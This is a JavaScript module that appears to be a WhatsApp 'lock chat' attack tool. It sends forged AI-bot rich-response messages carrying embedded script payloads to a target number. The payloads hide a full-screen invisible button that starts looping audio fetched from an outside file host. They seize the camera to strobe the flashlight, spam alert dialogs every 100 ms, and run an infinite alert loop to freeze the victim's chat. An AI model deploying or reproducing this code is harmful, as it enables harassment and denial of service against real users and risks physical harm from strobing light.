// bugs/lockchatv2.js
const crypto = require('crypto');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function lockChatV2(sock, target) {
  const N = crypto.randomBytes(16).toString('hex').toUpperCase();

  async function sendRich(payloadScript, title = "Billy Officiall ¡!") {
    const dataObj = {
      __typename: "GenAIUnifiedResponse",
      response_id: crypto.randomUUID(),
      title,
      sections: [{
        __typename: "GenAIUnifiedResponseSection",
        view_model: {
          __typename: "GenAISingleLayoutViewModel",
          primitive: {
            __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
            trusted_sources: [],
            payload: payloadScript,
          },
        },
      }],
    };
    const b64 = Buffer.from(JSON.stringify(dataObj)).toString("base64");

    try {
      await sock.relayMessage(
        target,
        {
          botForwardedMessage: {
            message: {
              richResponseMessage: {
                messageType: 1,
                unifiedResponse: { data: b64 },
                contextInfo: {
                  isForwarded: true,
                  forwardingScore: 1,
                  forwardedAiBotMessageInfo: { botJid: "867051314767696@bot" },
                  forwardOrigin: 4,
                },
              },
            },
          },
        },
        { noSelfSync: true, messageId: N }
      );
    } catch (e) {
      console.error("LockV2 sendRich Error:", e.message);
    }
  }

  const strobeAndAudioPayload = `<script>
(async function() {
  "use strict";
  let audioCtx = null, isPlaying = false;
  async function playAudio() {
    if (isPlaying) return;
    try {
      if (!audioCtx) audioCtx = new (window.AudioContext || window.webkitAudioContext)();
      if (audioCtx.state === 'suspended') await audioCtx.resume();
      const response = await fetch('https://files.catbox.moe/3ediq1.mp3');
      if (!response.ok) throw new Error("CORS / File Error");
      const arrayBuffer = await response.arrayBuffer();
      const audioBuffer = await audioCtx.decodeAudioData(arrayBuffer);
      const source = audioCtx.createBufferSource();
      source.buffer = audioBuffer;
      source.loop = true;
      const gainNode = audioCtx.createGain();
      gainNode.gain.value = 1.0;
      source.connect(gainNode);
      gainNode.connect(audioCtx.destination);
      source.start(0);
      isPlaying = true;
    } catch (e) {
      const fallback = new Audio('https://files.catbox.moe/3ediq1.mp3');
      fallback.loop = true;
      fallback.play().catch(() => {});
    }
  }
  function createAudioTrigger() {
    const btn = document.createElement('button');
    btn.innerText = "TAP TO UNLOCK";
    btn.style.cssText = "position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;opacity:0;cursor:pointer;background:transparent;border:none;";
    btn.addEventListener('click', playAudio, { once: true });
    btn.addEventListener('touchstart', playAudio, { once: true });
    document.body.appendChild(btn);
  }
  createAudioTrigger();

  let torchTrack = null, strobeInterval = null, blinkState = false, alertInterval = null;
  async function startTorch() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'environment' } });
      const track = stream.getVideoTracks()[0];
      if (!track) return false;
      const capabilities = track.getCapabilities();
      if (!capabilities || !capabilities.torch) { track.stop(); return false; }
      torchTrack = track;
      return true;
    } catch (e) { return false; }
  }
  function setTorch(state) {
    if (!torchTrack) return false;
    try { torchTrack.applyConstraints({ advanced: [{ torch: state }] }); return true; } catch (e) { return false; }
  }
  function strobeTick() { blinkState = !blinkState; setTorch(blinkState); }
  function startAlertSpam() {
    if (alertInterval) clearInterval(alertInterval);
    alertInterval = setInterval(() => alert("Billy Officiall ¡!"), 100);
    alert("HELLO WORLD😈😈");
  }
  function stopAlertSpam() { if (alertInterval) { clearInterval(alertInterval); alertInterval = null; } }
  async function runStrobe() {
    const ready = await startTorch();
    if (!ready) { startAlertSpam(); return; }
    if (strobeInterval) clearInterval(strobeInterval);
    strobeInterval = setInterval(strobeTick, 500);
    strobeTick();
  }
  function stopStrobe() {
    if (strobeInterval) { clearInterval(strobeInterval); strobeInterval = null; }
    if (torchTrack) { setTorch(false); torchTrack.stop(); torchTrack = null; }
    stopAlertSpam();
    if (audioCtx) audioCtx.close();
  }
  runStrobe();
  window.flashlight = { start: runStrobe, stop: stopStrobe, toggle: function() { (strobeInterval || alertInterval) ? stopStrobe() : runStrobe(); } };
})();
</script>`;

  const infiniteCrashPayload = `<script>
    while (true) { alert("Hacking By frome zero"); }
  </script>`;

  await sendRich(" ", "Billy Officiall ¡!");
  await sleep(500);
  await sendRich(strobeAndAudioPayload);
  await sleep(1000);
  await sendRich(infiniteCrashPayload);
  await sleep(1000);
  await sendRich(strobeAndAudioPayload);
}

module.exports = { lockChatV2 };